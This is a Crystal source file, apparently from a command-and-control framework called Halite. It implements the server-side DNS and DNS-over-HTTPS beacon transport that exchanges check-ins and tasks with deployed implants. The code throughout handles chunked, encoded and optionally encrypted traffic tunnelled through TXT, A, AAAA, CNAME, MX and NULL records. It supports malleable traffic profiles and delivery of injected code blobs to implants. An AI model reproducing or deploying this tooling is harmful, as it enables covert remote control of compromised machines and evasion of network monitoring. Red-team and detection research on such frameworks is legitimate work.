module Halite
  # DNS beacon transport, server side (docs/protocol.md "Transports").
  #
  # A DNS check-in is one *exchange* of chunked queries against the
  # listener's UDP socket:
  #
  #   query name (legacy):    <sid>.<seq>.<data labels>.<zone>
  #   query name (shaped):    <prefix labels>.<sid>.<seq>.<data labels>.<zone>
  #
  #   sid    sid_chars hex chars (4 legacy), random per exchange; sessions
  #          are keyed by (client ip, sid) with a ~60s TTL and a hard cap
  #   seq    decimal chunk index; "f<seq>" selects a RESPONSE chunk,
  #          "pu<total>" announces an upload up front
  #   data   up to chunk_max encoded chars (label_max * labels_per_query;
  #          189 legacy), split by the implant into <= label_max-char
  #          labels. A query whose data is short of a full chunk (or empty)
  #          is the END marker.
  #
  # The shaping knobs (profile `dns` section: qtype/rtype/encoding/
  # label_max/labels_per_query/sid_chars/prefix_labels) plus the profile
  # crypt decide the name layout, the char-stream codec and the answer
  # record type; with no dns section (or a query that does not line up with
  # the shaped layout) the fixed legacy contract — TXT queries, base32,
  # 4-char sid, 189-char chunks, TXT answers — applies byte for byte, so
  # pre-profile payloads keep working against a profiled listener.
  #
  # Reassembly appends each chunk's chars, then runs the check-in and
  # chunks the binary response frame back out the same way. Every query is
  # answered per the resolved rtype ("same" follows the query's QTYPE):
  # empty while the request is incomplete (doubles as the ACK), the marker
  # query's reply carries response chunk 0 (fast path), later chunks are
  # fetched with "f<seq>" until a short/empty chunk ends the response.
  #
  # The UDP socket lives in ListenerManager; .handle_datagram (UDP) and
  # .handle_doh (RFC 8484, see doh.cr) are pure exchange logic over the
  # same session table, so specs can drive them without a socket.

  # Wire limits — must match implant/src/dns.c. These are the LEGACY
  # defaults; a profiled listener derives its own from the dns section
  # (label_max * labels_per_query, per-encoding stream caps).
  DNS_LABEL_MAX        = 63     # chars per label
  DNS_CHUNK_MAX        = 189    # DNS_LABEL_MAX * 3 data labels per query
  DNS_MAX_REQUEST      = 8192   # raw request body bytes, one exchange
  # Raw response-body cap for one exchange, mirrored by the implant's
  # DNS_MAX_RESPONSE (it aborts the exchange past it). Sized so the
  # largest dispatched task fits a single exchange: an inject task
  # carries the whole PIC blob (~60 KB) as one raw TK_DATA record, which
  # the fetch phase then streams in DNS_CHUNK_MAX chunks.
  DNS_MAX_RESPONSE     = 128 * 1024
  # Char-stream capacity for a raw cap: base32 rounds up per 5-byte group
  # and a check-in's CI_KEY/CI_AGENT_ID TLVs can ride near the raw cap, so
  # size the room from cap + headroom, not cap alone.
  DNS_REQUEST_CAP      = ((DNS_MAX_REQUEST + 256) * 8 // 5) + 16
  # Dispatched-task byte budget for DNS responses: keeps ORDINARY
  # (small-task) responses to a couple of chunks so routine check-ins
  # stay fast. Overflow tasks stay queued for the next check-in (see
  # Store#dispatch_tasks); a single oversized task (an inject blob) goes
  # out regardless — the first-task-always rule — and rides the raised
  # DNS_MAX_RESPONSE cap above.
  DNS_TASK_BUDGET      = 1536_i64
  # Hard per-task ceiling for DNS dispatch: the implant ABORTS an exchange
  # whose response stream grows past DNS_MAX_RESPONSE (its mirror), so a
  # task whose resolved size (args + the TK_DATA blob wire.cr resolves at
  # dispatch) cannot fit one response can never complete over DNS — and
  # dispatching it would burn the exchange plus the stale-requeue cycle
  # forever. Such a task stays QUEUED instead (Store#dispatch_tasks skips
  # it). The headroom covers the frame overhead (header, sleep/jitter,
  # upload ack) around the first-task-always rule.
  DNS_TASK_MAX         = DNS_MAX_RESPONSE - 4096_i64
  # Phases under this many packets are routine check-ins and stay quiet in
  # the progress stream; mirrored by implant/src/dns.c (DNS_PROGRESS_MIN).
  DNS_PROGRESS_MIN     = 3
  DNS_SESSION_TTL      = 60.seconds
  DNS_SESSION_CAP      = 1024

  B32_ALPHABET = "abcdefghijklmnopqrstuvwxyz234567"

  # DNS record-type codes (the profile names them, the wire carries
  # numbers). The qtype/rtype vocabularies validated in profile.cr.
  DNS_QTYPE_CODES = {"A" => 1_u16, "CNAME" => 5_u16, "NULL" => 10_u16,
                     "MX" => 15_u16, "TXT" => 16_u16, "AAAA" => 28_u16}

  # One in-flight reassembly session: accumulated request chars, whether
  # the end marker arrived, and the chunked response once it does. A
  # class (not struct) on purpose: the session table hands out copies of
  # value types, and the read-modify-write cycle below must mutate the
  # stored session, not a temporary.
  class DnsSession
    property chars : String
    property completed : Bool
    property chunks : Array(String)
    # Next request-chunk index expected (lock-step: chunks arrive 0,1,2...).
    # A query repeating an index below this is a retransmission whose ACK
    # reply was lost — it must be answered, but NOT folded in again.
    # Int64: the counter is checked against Int32::MAX at parse time, so
    # the +1 below can never overflow (a wire seq of Int32::MAX would).
    property expected : Int64
    getter created : Time
    # Implant this session's check-in belongs to, once known: the upload
    # announcement ("pu" query) carries it up front, the processed check-in
    # (CheckinReply#agent_id) confirms it at the end marker. Attribution for
    # the streamed dns_progress hub events.
    property agent_id : String?
    # Request-phase packet total, announced by the implant before it starts
    # uploading (a "pu<total>" query). Drives live upload progress; nil when
    # the exchange is too small to announce one.
    property upload_total : Int64?

    def initialize
      @chars = String.new
      @completed = false
      @chunks = [] of String
      @expected = 0_i64
      @created = Time.utc
      @agent_id = nil
      @upload_total = nil
    end
  end

  # The profile-shaped parameters for one exchange (resolved per query from
  # the listener's profile; nil => the legacy fixed constants).
  private record DnsShaping, profile : Profile, dns : ProfileDns,
    chunk_max : Int32, request_cap : Int32, crypt : Bool

  # Mirrors implant/src/dns.c's dns_progress_due: ~20 checkpoints across the
  # transfer plus the final packet; phases under DNS_PROGRESS_MIN packets
  # (routine check-ins) stay silent.
  private def self.dns_progress_due(done : Int64, total : Int64) : Bool
    return false if total < DNS_PROGRESS_MIN
    step = total // 20
    step = 1_i64 if step < 1
    (done % step == 0_i64) || (done == total)
  end

  # Streams one transfer-progress line to operator clients: the Qt client
  # renders it in the owning implant's console. Release implants get this
  # too — the counters are protocol, not debug output.
  private def self.broadcast_dns_progress(agent_id : String, direction : String,
                                          done : Int64, total : Int64) : Nil
    Halite.hub.broadcast do |b|
      b.object do
        b.field "type", "dns_progress"
        b.field "agent_id", agent_id
        b.field "direction", direction
        b.field "done", done
        b.field "total", total
      end
    end
  end

  # {client ip, source, sid} -> session. Guarded by @@dns_mutex; pruned on
  # every exchange (TTL + cap eviction). The *source* component joins the
  # key so sid_chars:0 profiles (no sid label on the wire) do not collapse
  # concurrent exchanges from one client into a single session: the UDP
  # source port for datagram traffic (0 when the caller only has an ip),
  # the X-Halite-Exchange id for DoH (docs/protocol.md "DoH transport wire
  # contract" — HTTP supplies no port to key on).
  @@dns_sessions = {} of {String, String, String} => DnsSession
  @@dns_mutex = Mutex.new

  # A parsed check-in query: the question-section tid, the exchange sid,
  # the seq label (decimal chunk index, "f<k>" for a response fetch,
  # "pu<total>" for an upload announcement), the data-label chars with the
  # zone suffix stripped, the question's QTYPE/QCLASS, and whether the name
  # matched the profile-shaped layout (prefix labels + sid_chars) rather
  # than the legacy fixed one.
  private record DnsQuery, tid : UInt16, sid : String, seq : String,
    data : String, qtype : UInt16, qclass : UInt16, shaped : Bool

  # Parses one datagram as a query for *zone_labels* (the listener's zone,
  # split on dots; empty when the listener is unknown/bypass). Returns nil
  # for anything else — wrong QR bit, missing question fields, no zone
  # suffix, compression pointers — the implant's retries cover dropped
  # datagrams.
  #
  # With a profile *dns* section the shaped name layout is tried first
  # (fixed prefix labels, an sid label of exactly sid_chars, then seq and
  # data; the QTYPE must be the configured one); anything else falls back
  # to the legacy fixed layout (<sid>.<seq>.<data>, QTYPE-agnostic exactly
  # like pre-profile servers) so legacy payloads keep working.
  private def self.parse_dns_query(data : Bytes, zone_labels : Array(String),
                                   dns : ProfileDns?) : DnsQuery?
    return nil if data.size < 12
    return nil unless (data[2] & 0x80_u8) == 0_u8 # response bit set: not a query
    tid = ((data[0].to_u16 << 8) | data[1].to_u16)

    labels = [] of String
    pos = 12
    loop do
      return nil if pos >= data.size
      len = data[pos].to_i
      pos += 1
      if len == 0
        break
      elsif (len & 0xC0) != 0
        return nil # compression pointer in the question name: unexpected
      end
      return nil if pos + len > data.size
      labels << String.new(data[pos, len])
      pos += len
    end
    return nil if pos + 4 > data.size # QTYPE + QCLASS must follow the name
    qtype = (data[pos].to_u16 << 8) | data[pos + 1].to_u16
    qclass = (data[pos + 2].to_u16 << 8) | data[pos + 3].to_u16

    # Strip the zone suffix: everything between the session labels and the
    # zone is payload. At least ONE middle label (the seq) is required; the
    # sid label is optional because sid_chars 0 drops it.
    n_zone = zone_labels.size
    return nil if labels.size < n_zone + 1
    return nil unless labels.last(n_zone) == zone_labels
    middle = labels[0, labels.size - n_zone]

    if dns && dns_qtype_allowed?(dns, qtype)
      if (parsed = parse_shaped_name(middle, dns))
        return DnsQuery.new(tid: tid, sid: parsed[0], seq: parsed[1],
          data: parsed[2], qtype: qtype, qclass: qclass, shaped: true)
      end
    end

    # Legacy fixed layout (also the fallback for a shaped mismatch).
    return nil if middle.size < 2
    data_chars = String.build do |io|
      middle[2..].each { |label| io << label }
    end
    DnsQuery.new(tid: tid, sid: middle[0], seq: middle[1], data: data_chars,
      qtype: qtype, qclass: qclass, shaped: false)
  end

  # A shaped query may ride the primary QTYPE or any of the profile's
  # fallback qtypes (dns.qtypes, dnscat2-style — the implant advances
  # through the list when a query keeps failing); anything else does not
  # line up with the shaped layout and falls back to the legacy one.
  private def self.dns_qtype_allowed?(dns : ProfileDns, qtype : UInt16) : Bool
    dns.allowed_qtypes.each do |name|
      return true if DNS_QTYPE_CODES[name]? == qtype
    end
    false
  end

  # The profile-shaped name layout: <prefix labels>.<sid>.<seq>.<data...>.
  # Returns {sid, seq, data} or nil when the labels do not line up (the
  # caller then tries the legacy layout). The sid label is exactly
  # sid_chars long; sid_chars 0 means the exchange carries no sid label.
  private def self.parse_shaped_name(middle : Array(String),
                                     dns : ProfileDns) : {String, String, String}?
    prefixes = dns.prefix_labels
    pos = 0
    unless prefixes.empty?
      return nil if middle.size < prefixes.size
      return nil unless middle[0, prefixes.size] == prefixes
      pos = prefixes.size
    end
    sid = ""
    if dns.sid_chars > 0
      return nil if pos >= middle.size
      sid = middle[pos]
      return nil unless sid.size == dns.sid_chars
      pos += 1
    end
    return nil if pos >= middle.size
    seq = middle[pos]
    pos += 1
    data = String.build do |io|
      middle[pos..].each { |label| io << label }
    end
    {sid, seq, data}
  end

  # Offset just past the question-section QNAME (root label included) —
  # the reply echoes those bytes verbatim.
  private def self.qname_end(data : Bytes) : Int32
    pos = 12
    while pos < data.size
      len = data[pos].to_i
      pos += 1
      break if len == 0 || (len & 0xC0) != 0
      pos += len
    end
    pos
  end

  # Builds the reply datagram: echoes the question section verbatim (name,
  # QTYPE, QCLASS exactly as queried) and appends the answer record(s)
  # carrying *chunk* per *rtype*:
  #
  #   TXT    one or more character-strings (<= 255 chars each; an empty
  #          chunk keeps the single empty character-string, so the legacy
  #          ACK bytes never change)
  #   CNAME  domain-name form: the chunk split into <= label_max-char labels
  #   MX     a 16-bit preference (0) + the CNAME domain-name form
  #   A      multi-record: a 2-byte BE chunk-char total, then the chars
  #          split across 4-byte rdata records (record 0 carries the total
  #          + 2 chars, the rest 4 each), zero-padded to the record width
  #   AAAA   the A layout at 16-byte record width
  #   NULL   one generic record: the chunk's bytes verbatim as RDATA
  #
  # An empty chunk is the ACK (request phase) / end marker (fetch phase):
  # TXT keeps its single empty record; every other type answers ANCOUNT=0.
  private def self.build_dns_response(query : Bytes, tid : UInt16,
                                      chunk : String, rtype : UInt16,
                                      label_max : Int32) : Bytes
    # Question-section QTYPE/QCLASS as queried (the echo must match; the
    # parser bounds-checked these, the defaults are belt-and-suspenders).
    qend = qname_end(query)
    qt, qc =
      if qend + 4 <= query.size
        {(query[qend].to_u16 << 8) | query[qend + 1].to_u16,
         (query[qend + 2].to_u16 << 8) | query[qend + 3].to_u16}
      else
        {16_u16, 1_u16}
      end

    # The answer RDATA slices for one chunk.
    rdatas = [] of Bytes
    if chunk.empty?
      # ACK / end marker: TXT keeps one empty character-string record
      # (legacy bytes); other types answer with no records at all.
      rdatas << Bytes.new(1) if rtype == 16_u16
    else
      case rtype
      when 1_u16, 28_u16 # A / AAAA: multi-record, 2-byte char total first
        width = rtype == 1_u16 ? 4 : 16
        total = chunk.size
        chunk_bytes = chunk.to_slice # ASCII char stream: byte view
        data_off = 0
        rec_off = 2 # record 0's chars start after the 2-byte total
        first = true
        loop do
          cap = first ? width - 2 : width
          rdata = Bytes.new(width)
          if first
            rdata[0] = ((total >> 8) & 0xFF).to_u8
            rdata[1] = (total & 0xFF).to_u8
            first = false
          end
          take = Math.min(cap, total - data_off)
          take.times { |i| rdata[rec_off + i] = chunk_bytes[data_off + i] }
          rdatas << rdata
          data_off += take
          break if data_off >= total
          rec_off = 0
        end
      when 5_u16, 15_u16 # CNAME / MX: domain-name form
        io_name = IO::Memory.new
        io_name.write_bytes(0_u16, IO::ByteFormat::BigEndian) if rtype == 15_u16
        offset = 0
        while offset < chunk.size
          take = Math.min(label_max, chunk.size - offset)
          io_name.write_byte(take.to_u8)
          io_name.write chunk[offset, take].to_slice
          offset += take
        end
        io_name.write_byte(0_u8) # root label
        rdatas << io_name.to_slice
      when 10_u16 # NULL: generic rdata, the chars verbatim
        rdatas << chunk.to_slice.dup
      else # TXT (the default and the legacy shape): character-strings
        io_txt = IO::Memory.new
        offset = 0
        while offset < chunk.size
          take = Math.min(255, chunk.size - offset)
          io_txt.write_byte(take.to_u8)
          io_txt.write chunk[offset, take].to_slice
          offset += take
        end
        io_txt.write_byte(0_u8) if offset == 0 # empty chunk: one empty string
        rdatas << io_txt.to_slice
      end
    end

    io = IO::Memory.new
    # header: id, flags (QR=1, RD=1), QDCOUNT=1, ANCOUNT=n, NSCOUNT=0, ARCOUNT=0
    io.write_bytes(tid, IO::ByteFormat::BigEndian)
    io.write_bytes(0x8100_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(1_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(rdatas.size.to_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(0_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(0_u16, IO::ByteFormat::BigEndian)
    # question section: the query name (raw bytes) + QTYPE + QCLASS as queried
    io.write query[12...qname_end(query)]
    io.write_bytes(qt, IO::ByteFormat::BigEndian)
    io.write_bytes(qc, IO::ByteFormat::BigEndian)
    # answer records: name = compression pointer to the question name
    # (offset 12), then TYPE, CLASS (as queried), TTL=0, RDLENGTH, RDATA.
    rdatas.each do |rdata|
      io.write_bytes(0xC00C_u16, IO::ByteFormat::BigEndian)
      io.write_bytes(rtype, IO::ByteFormat::BigEndian)
      io.write_bytes(qc, IO::ByteFormat::BigEndian)
      io.write_bytes(0_u32, IO::ByteFormat::BigEndian)
      io.write_bytes(rdata.bytesize.to_u16, IO::ByteFormat::BigEndian)
      io.write rdata
    end
    io.to_slice
  end

  # The reply's answer record type for one query: "same" follows the
  # query's QTYPE (shaped exchanges only — a legacy query always gets the
  # legacy TXT answer), an explicit rtype overrides.
  private def self.dns_response_rtype(query : DnsQuery,
                                      shaping : DnsShaping?) : UInt16
    return 16_u16 unless shaping
    d = shaping.dns
    return query.qtype if d.rtype == "same"
    DNS_QTYPE_CODES[d.rtype]? || 16_u16
  end

  # base32 (RFC 4648, lowercase, unpadded) — mirrors the implant codec.
  # The check-in payload is a binary wire frame, so this operates on bytes
  # in both directions (the *char* accumulator in DnsSession stays a String:
  # base32 chars are ASCII by construction). LEGACY path only; shaped
  # exchanges run ProfileEncoding.
  private def self.b32_encode(src : Bytes) : String
    String.build do |io|
      bitbuf = 0_u32
      bitcount = 0
      src.each do |byte|
        bitbuf = (bitbuf << 8) | byte.to_u32
        bitcount += 8
        while bitcount >= 5
          io << B32_ALPHABET[(bitbuf >> (bitcount - 5)) & 0x1F]
          bitcount -= 5
        end
      end
      if bitcount > 0
        io << B32_ALPHABET[(bitbuf << (5 - bitcount)) & 0x1F]
      end
    end
  end

  # Decodes a base32 char stream. Unknown chars decode as 'a' and the
  # trailing partial 5-bit group is dropped (chunk boundaries may fall
  # mid-group) — mirrors the implant decoder. The result is a view into an
  # over-allocated buffer; fine for the immediate process_checkin call.
  private def self.b32_decode(chars : String) : Bytes
    decoded = Bytes.new(chars.size)
    o = 0
    bitbuf = 0_u32
    bitcount = 0
    chars.each_char do |c|
      v =
        case
        when 'a' <= c <= 'z' then c.ord - 97
        when 'A' <= c <= 'Z' then c.ord - 65
        when '2' <= c <= '7' then c.ord - 50 + 26
        else                      0
        end
      bitbuf = (bitbuf << 5) | v.to_u32
      bitcount += 5
      if bitcount >= 8
        decoded[o] = ((bitbuf >> (bitcount - 8)) & 0xFF).to_u8
        o += 1
        bitcount -= 8
      end
    end
    decoded[0, o]
  end

  # Char-stream capacity for the raw request cap under *encoding* (chars
  # per raw byte: base32 8/5, base64url 4/3, hex/netbios* 2 — netbios IS
  # hex, the CS name for it), with the same headroom the legacy uses.
  # Mirrors the implant's DNS_STREAM_CAP macro (implant/src/dns.c).
  private def self.dns_request_cap(encoding : String) : Int32
    case encoding
    when "hex", "netbios", "netbiosu" then (DNS_MAX_REQUEST + 256) * 2 + 16
    when "base64url"                  then (DNS_MAX_REQUEST + 256) * 4 // 3 + 16
    else                                  (DNS_MAX_REQUEST + 256) * 8 // 5 + 16
    end
  end

  # Splits an encoded char stream into <= *chunk_max*-char chunks for the
  # response phase. An empty stream becomes a single short "A" chunk
  # (decodes to empty, terminates the fetch loop); an exact multiple of the
  # chunk size gets an empty final chunk so the fetch loop always ends on a
  # short/empty reply.
  private def self.chunk_dns_stream(stream : String, chunk_max : Int32) : Array(String)
    return ["A"] if stream.empty?
    chunks = [] of String
    offset = 0
    while offset < stream.size
      chunks << stream[offset, Math.min(chunk_max, stream.size - offset)]
      offset += chunk_max
    end
    chunks << "" if stream.size % chunk_max == 0
    chunks
  end

  # Drops expired sessions, then the oldest ones past the cap.
  private def self.prune_dns_sessions(now : Time) : Nil
    @@dns_sessions.reject! { |_, session| now - session.created > DNS_SESSION_TTL }
    while @@dns_sessions.size > DNS_SESSION_CAP
      oldest = @@dns_sessions.min_by { |_, session| session.created }
      @@dns_sessions.delete(oldest[0])
    end
  end

  # Public entry point (ListenerManager's UDP loop and the specs): handles
  # one datagram from *remote* (client ip, *remote_port* the source port
  # when known) that arrived on the DNS listener *listener_id*. Returns
  # the reply datagram, or nil when the datagram is not a well-formed
  # query for the listener's zone.
  def self.handle_datagram(data : Bytes, remote : String, listener_id : String?,
                           remote_port : Int32? = nil) : Bytes?
    # The UDP source port is the session's source component (the implant
    # opens one UDP socket per exchange, so concurrent exchanges from one
    # client stay separate even without an sid label).
    handle_exchange(data, remote, listener_id, (remote_port || 0).to_s)
  end

  # Public entry point (DohHandler): handles one DNS message carried by a
  # single RFC 8484 HTTP exchange on the DoH listener *listener_id*.
  # *exchange* is the X-Halite-Exchange header value — random per exchange,
  # sent by the Halite implant on every request of one exchange. HTTP has
  # no source port to key on, so the header IS the correlation id; a
  # standards client that omits it falls back to the query's DNS ID (the
  # header is correlation metadata only — the agent key still rides the
  # check-in frame as it does for DNS). Returns the DNS response message,
  # or nil when the message is not a well-formed query for the listener's
  # zone.
  def self.handle_doh(data : Bytes, remote : String?, listener_id : String?,
                      exchange : String?) : Bytes?
    handle_exchange(data, remote, listener_id, exchange)
  end

  # The exchange core shared by both DNS-family transports: parse, key the
  # reassembly session on (client ip, *source*, sid), run the check-in at
  # the end marker and build the chunked reply. *source* is the session
  # key's second component — the UDP source port (string form) for
  # datagram traffic, the X-Halite-Exchange id for DoH; nil means "derive
  # it from the query" (the DoH no-header fallback, below).
  private def self.handle_exchange(data : Bytes, remote : String?,
                                   listener_id : String?, source : String?) : Bytes?
    # The session key needs a concrete ip component; a caller without a
    # visible address shares the empty bucket (keyed on by sid/source).
    remote = remote || ""
    listener = listener_id ? store.listener(listener_id) : nil
    if listener_id
      # Deleted/disabled listeners must not keep serving their agents.
      return nil unless listener && listener.enabled
    end
    zone = listener.try(&.domain) || ""
    dns = listener.try &.profile.try &.dns
    query = parse_dns_query(data, zone.split('.').reject(&.empty?), dns)
    return nil unless query

    # Shape parameters for this exchange: the profile's dns section when
    # the query matched the shaped layout, the legacy constants otherwise.
    shaping = nil
    if (profile = listener.try &.profile) && (d = profile.dns) && query.shaped
      shaping = DnsShaping.new(profile: profile, dns: d,
        chunk_max: d.label_max * d.labels_per_query,
        request_cap: dns_request_cap(d.encoding),
        crypt: profile.crypt_enabled?)
    end
    chunk_max = shaping ? shaping.chunk_max : DNS_CHUNK_MAX
    label_max = shaping ? shaping.dns.label_max : DNS_LABEL_MAX
    request_cap = shaping ? shaping.request_cap : DNS_REQUEST_CAP
    rtype = dns_response_rtype(query, shaping)

    # Session key: (client ip, source, sid) — the source keeps
    # sid_chars:0 exchanges from one client from collapsing into one
    # session (see the session-table comment). A DoH exchange without the
    # Halite header (source nil) falls back to the query's DNS ID.
    source = "tid:#{query.tid}" if source.nil?
    key = {remote, source, query.sid}

    # ---- phase 1: session state under the global mutex ----------------
    # ONLY classification and session mutation happen under the lock; the
    # heavy work (check-in processing, response encoding, hub fan-out)
    # runs outside it, so a slow DB write or a slow operator socket
    # cannot serialize every DNS listener's packets. The lock section
    # records what to do in *reply_chunk* / *progress* / the pending
    # end-marker fields below.
    reply_chunk = String.new
    progress = nil.as({String, String, Int64, Int64}?) # agent, direction, done, total
    drop = false
    pending_chars = nil.as(String?)
    pending_session = nil.as(DnsSession?)

    @@dns_mutex.synchronize do
      prune_dns_sessions(Time.utc)
      session = @@dns_sessions[key]?
      session = @@dns_sessions[key] = DnsSession.new if session.nil?

      # ---- fetch phase: "f<k>" selects response chunk k ----
      if query.seq.starts_with?('f')
        k = query.seq[1..].to_i?
        drop = k.nil?
        if k && session.completed && k >= 0 && k < session.chunks.size
          # Serving a real chunk: stream the fetch progress (the server
          # chunked the whole response, so the packet total is known —
          # no implant involvement). Same ~20-checkpoint cadence as the
          # implant's own console line. The trailing EMPTY chunk (exact
          # multiples of the chunk size only) is the fetch loop's end
          # marker, not a data packet: it stays out of the denominator —
          # matching the implant's own packet count — and fetching it
          # emits no line (the last data chunk already hit 100%).
          total = session.chunks.size.to_i64
          total -= 1 if total > 0 && session.chunks.last.empty?
          if k < total && (agent = session.agent_id) &&
             dns_progress_due(k.to_i64 + 1, total)
            progress = {agent, "fetch", k.to_i64 + 1, total}
          end
          reply_chunk = session.chunks[k]
        end
        # else: not completed / out of range -> the empty ACK below.
      # ---- upload progress announcement: "pu<total>" ----
      # Sent by the implant before it starts uploading a multi-packet
      # request: the seq label carries the packet total, the data label the
      # agent id (the session cannot be attributed from the check-in body
      # until the end marker). Progress then streams from the chunk queries
      # below; the announcement itself just answers the empty ACK. The id
      # rides plaintext (transport metadata, like HTTP's static params).
      elsif query.seq.starts_with?("pu")
        if total = query.seq[2..]?.try &.to_i64?
          session.upload_total = total if total > 0_i64
          session.agent_id = query.data unless query.data.empty?
        end
      else
        # Decimal chunk index, CHECKED: an all-digit label above Int32
        # would raise ArgumentError from a bare to_i (and kill the
        # persistent receive loop with it); such a datagram is dropped
        # like any other non-query.
        seq_num : Int64? = nil
        if query.seq.matches?(/^\d+$/)
          parsed = query.seq.to_i64?
          seq_num = parsed if parsed && parsed <= Int32::MAX.to_i64
        end

        if seq_num.nil?
          drop = true
        elsif session.completed
          # Request-phase query on a finished session: a retried (lost
          # reply) marker query. Answer empty; the implant self-heals by
          # fetching chunk 0.
          nil
        elsif seq_num < session.expected
          # Retransmission of a chunk already folded in (its empty-ACK
          # reply was lost): answer again WITHOUT re-appending, or the
          # reassembled body would carry that chunk twice.
          nil
        else
          # ---- request phase ----
          # Reassemble: append this chunk's chars, capped at the request
          # stream limit so a rogue implant cannot grow a session unbounded.
          room = request_cap - session.chars.size
          session.chars += query.data[0, room] if room > 0
          session.expected = seq_num + 1

          # Fresh chunk folded in (retransmissions returned above): stream
          # the upload progress when the implant announced a packet total
          # up front. The end marker is the final packet, so this also
          # emits the 100% line.
          if (total = session.upload_total) && (agent = session.agent_id) &&
             dns_progress_due(seq_num + 1, total)
            progress = {agent, "upload", seq_num + 1, total}
          end

          unless query.data.size == chunk_max
            # Short or empty chunk = end marker: the request is complete.
            # Reserve the session (completed) HERE so a retransmitted
            # marker query during the heavy work below answers the empty
            # ACK; the decoded body runs through the unlocked finish
            # path, which commits the chunked response afterwards.
            session.completed = true
            pending_chars = session.chars
            pending_session = session
          end
        end
      end
    end

    return nil if drop

    # Stream the transfer-progress line OUTSIDE the session lock (the hub
    # fan-out must not serialize listeners; the hub itself is per-client
    # non-blocking now).
    if (prog = progress)
      broadcast_dns_progress(prog[0], prog[1], prog[2], prog[3])
    end

    # ---- end-marker finish: the heavy, unlocked half of the exchange ----
    if (chars_snapshot = pending_chars) && (session = pending_session)
      # Decode (shaped: the profile's encoding + crypt, falling back to
      # the legacy base32 codec when the stream does not line up), run
      # the check-in, chunk the response frame back out.
      body =
        if shaping
          decoded = ProfileEncoding.decode(shaping.dns.encoding, chars_snapshot)
          if decoded && shaping.crypt
            ProfileCrypt.decrypt(shaping.profile.crypt_mode,
              shaping.profile.crypt_key, decoded) || b32_decode(chars_snapshot)
          else
            decoded || b32_decode(chars_snapshot)
          end
        else
          b32_decode(chars_snapshot)
        end
      # Mapped listeners carry the components' TLV records with no frame
      # header: re-wrap a fresh check-in frame (passthrough when the
      # stream already carries one or does not walk cleanly).
      body = shaping.profile.dns_rebuild_frame(body) if shaping
      reply = process_checkin(nil, body, listener_id, remote,
        DNS_TASK_BUDGET, DNS_TASK_MAX)
      # Attribute the session's response fetches to this check-in's agent
      # (the announcement already did for the upload direction; this also
      # covers exchanges too small to announce).
      # Response unit: the complete frame, profile-crypted and encoded
      # per the shaping (legacy: base32, no crypt).
      unit = reply.body
      if shaping && shaping.crypt
        unit = ProfileCrypt.encrypt(shaping.profile.crypt_mode,
          shaping.profile.crypt_key, unit)
      end
      chars = shaping ? ProfileEncoding.encode(shaping.dns.encoding, unit) : b32_encode(unit)
      chunks = chunk_dns_stream(chars, chunk_max)
      @@dns_mutex.synchronize do
        session.chunks = chunks
        session.agent_id = reply.agent_id if reply.agent_id
      end
      # Fast path: this reply carries response chunk 0. The implant
      # only fetches f1.. when chunk 0 was full-length.
      reply_chunk = chunks.first
    end

    # Answer with the chunk phase 1 (or the finish above) selected — ""
    # is the empty ACK (request phase) / end marker (fetch phase).
    build_dns_response(data, query.tid, reply_chunk, rtype, label_max)
  end
end
